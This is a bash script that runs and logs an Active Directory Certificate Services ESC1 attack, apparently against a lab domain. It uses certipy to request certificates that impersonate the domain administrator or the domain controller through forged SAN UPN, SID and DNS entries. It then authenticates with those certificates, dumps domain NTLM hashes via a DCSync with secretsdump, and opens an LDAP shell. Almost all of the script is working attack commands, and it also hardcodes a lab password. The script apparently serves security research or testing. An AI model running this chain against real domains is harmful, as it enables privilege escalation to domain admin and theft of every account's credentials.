#!/usr/bin/env bash
# W3 ESC1 Linux attack transcript.
# Every command is echoed exactly as run, then its real output. No editing of
# values. Usage: ./esc1-linux.sh <label>
set -u
LABEL="${1:-escfull}"
DOMAIN=lab.local
DC=10.0.0.10
CA=10.0.0.11
CANAME=LAB-CA01-CA
UP='alice@lab.local'
PW='P@ssw0rd-alice'
DSID='S-1-5-21-1111111111-2222222222-3333333333'
WORK="$HOME/w3/esc1-$LABEL"
rm -rf "$WORK"; mkdir -p "$WORK"; cd "$WORK" || exit 1

run() {
  echo "==================================================================="
  echo "\$ $*"
  echo "-------------------------------------------------------------------"
  "$@" 2>&1
  echo "[exit=$?]"
  echo
}

echo "### ESC1 Linux transcript, label=$LABEL, $(date -u '+%Y-%m-%dT%H:%M:%SZ') UTC"
echo "### host: $(hostname)  certipy: $(certipy --version 2>&1 | head -1)"
echo

echo "########## 0. state before the attack ##########"
run certipy find -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -template ESC1-SAN -stdout
run certipy account read -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -user administrator

echo "########## A. SAN UPN, no SID ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC1-SAN -upn 'administrator@lab.local' -out a-upn
run certipy cert -pfx a-upn.pfx -nokey -out a-upn.crt
echo "\$ openssl x509 -in a-upn.crt -noout -text | sed -n '/Subject Alternative Name/,+4p'"
openssl x509 -in a-upn.crt -noout -text | sed -n '/Subject Alternative Name/,+4p'
echo
run certipy auth -pfx a-upn.pfx -dc-ip "$DC" -ns "$DC"

echo "########## B. SAN UPN + SID 500 ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC1-SAN -upn 'administrator@lab.local' -sid "$DSID-500" -out b-upn-sid
run certipy cert -pfx b-upn-sid.pfx -nokey -out b-upn-sid.crt
echo "\$ openssl x509 -in b-upn-sid.crt -noout -text | sed -n '/Subject Alternative Name/,+6p'"
openssl x509 -in b-upn-sid.crt -noout -text | sed -n '/Subject Alternative Name/,+6p'
echo
run certipy auth -pfx b-upn-sid.pfx -dc-ip "$DC" -ns "$DC"

echo "########## B2. proof of privilege: DCSync with the obtained TGT ##########"
if [ -f b-upn-sid.ccache ]; then
  echo "\$ KRB5CCNAME=b-upn-sid.ccache secretsdump.py -k -no-pass lab.local/administrator@dc01.lab.local -just-dc-ntlm"
  KRB5CCNAME="$WORK/b-upn-sid.ccache" timeout 180 secretsdump.py -k -no-pass \
      'lab.local/administrator@dc01.lab.local' -just-dc-ntlm 2>&1 | head -20
  echo "[exit=$?]"
  echo
fi

echo "########## C. SAN SID URL only (tag:microsoft.com,2022-09-14:sid:) ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC1-SAN -sid "$DSID-500" -out c-sidonly
run certipy cert -pfx c-sidonly.pfx -nokey -out c-sidonly.crt
echo "\$ openssl x509 -in c-sidonly.crt -noout -text | sed -n '/Subject:/,+12p'"
openssl x509 -in c-sidonly.crt -noout -text | sed -n '/Subject:/,+12p'
echo
run certipy auth -pfx c-sidonly.pfx -dc-ip "$DC" -ns "$DC"

echo "########## D. SAN DNS dc01.lab.local (machine identity) ##########"
run certipy req -u "$UP" -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC1-SAN -dns 'dc01.lab.local' -sid "$DSID-1000" -out d-dns-dc01
run certipy cert -pfx d-dns-dc01.pfx -nokey -out d-dns-dc01.crt
echo "\$ openssl x509 -in d-dns-dc01.crt -noout -text | sed -n '/Subject Alternative Name/,+6p'"
openssl x509 -in d-dns-dc01.crt -noout -text | sed -n '/Subject Alternative Name/,+6p'
echo
run certipy auth -pfx d-dns-dc01.pfx -dc-ip "$DC" -ns "$DC"

echo "########## E. Schannel / PassTheCert path with the B certificate ##########"
echo "\$ echo whoami | certipy auth -pfx b-upn-sid.pfx -dc-ip $DC -ns $DC -ldap-shell"
echo 'whoami' | certipy auth -pfx b-upn-sid.pfx -dc-ip "$DC" -ns "$DC" -ldap-shell 2>&1 | tail -20
echo "[exit=$?]"
echo

echo "########## F. negative control: bob has no Enroll ##########"
run certipy req -u 'bob@lab.local' -p "$PW" -dc-ip "$DC" -ns "$DC" -target "$CA" \
    -ca "$CANAME" -template ESC1-SAN -upn 'administrator@lab.local' -out f-bob

echo "########## files ##########"
ls -la
